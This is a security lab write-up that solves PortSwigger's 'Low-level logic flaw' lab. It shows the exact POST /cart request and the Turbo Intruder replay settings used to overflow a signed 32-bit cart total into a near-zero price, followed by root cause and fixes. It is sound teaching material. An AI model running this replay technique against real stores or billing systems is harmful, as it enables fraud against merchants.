# Lab 05 — Low-level logic flaw

![Status](https://img.shields.io/badge/Status-Solved-2ea44f?style=flat-square)
![Platform](https://img.shields.io/badge/Platform-PortSwigger%20Academy-ff6633?style=flat-square)
![Category](https://img.shields.io/badge/Category-Business%20Logic-0d9488?style=flat-square)
![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-d29922?style=flat-square)

[Italiano](../../business-logic/05-low-level-logic-flaw.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | **10 min** |
| **Session note** | Signed `int32` integer overflow on cart total via Turbo Intruder |
| **Tool** | Burp Suite (Repeater, Turbo Intruder) |
| **Class** | Integer Overflow / Low-Level Logic Flaw (CWE-190, CWE-840) |

## 📌 Summary

`POST /cart` capped per-request quantity (`quantity=99`; larger values
triggered `Quantity invalid`), yet allowed unlimited serial additions
and stored the running total in cents as a **signed 32-bit integer
(`int32`)**. Replaying `POST /cart` with Turbo Intruder wrapped the
total past $2^{31}-1$ cents into negative territory, then cheaper items
brought it back up to `$33.71` (under the `$100.00` store credit).

## 🔍 Mechanism & Attack

- **Observation:** raising `quantity` on a single request returned a
  validation error (`quantity invalid`), pointing to a per-request cap
  (`99`) rather than a cart-wide aggregate limit.
- **Setup:** sent `POST /cart` (`productId=1&quantity=99&redir=CART`)
  to Turbo Intruder serially (`concurrentConnections=1`,
  `requestsPerConnection=100`, `engine=Engine.BURP2`) in batches
  (e.g., `COUNT = 20`) until the `int32` counter (`2,147,483,647` cents)
  overflowed, returned just below zero, and was calibrated back to
  positive with *Cheshire Cat Grin* (`$96.59`).

~~~text
POST /cart HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

productId=1&quantity=99&redir=CART

# Turbo Intruder setup (no %s marker, serial replay):
#   concurrentConnections=1, requestsPerConnection=100, pipeline=False
#   engine=Engine.BURP2, COUNT=20 (run in batches; all 302 Found -> /cart)
# Final cart (32,136 items):
#   32123x Lightweight "l33t" Leather Jacket ($1337.00)
#          = 4,294,845,100 cents (int32 wrap mod 2^32 -> -$1221.96)
#      13x Cheshire Cat Grin ($96.59)
#          =       125,567 cents (+$1255.67)
# Total: $33.71 | Store credit: $100.00 (-> $66.29 after Place order)
~~~

- **Note:** **10 min** on the first Practitioner lab of the module.
  `32,123` jackets equal `324 × 99 + 47`; adding `13` *Cheshire Cat
  Grin* units sums to `4,294,970,667` cents (`4,294,970,667 - 2^32 =
  3,371`, i.e., `$33.71`).

## 🔧 Root Cause & Fix

- **Cause:** the monetary total is accumulated in a signed 32-bit
  integer without arithmetic overflow checks or an aggregate cart cap
  on total units/value.
- **Fix:** use safe wide/exact numeric types (`BigDecimal` / `NUMERIC`
  for money), check every multiplication and addition for overflow
  (`addExact` / `multiplyExact`), enforce cart-wide quantity limits, and
  reject negative or anomalous totals at checkout.

## 🏢 B2B SaaS Takeaway

> [!IMPORTANT]
> In SaaS billing engines, API usage counters, seat additions, or prepaid
> credits, always test **repeated accumulation** even when single calls
> enforce a cap (`max=99`): per-request limits do not stop `int32`
> wrap-around across cumulative line totals.
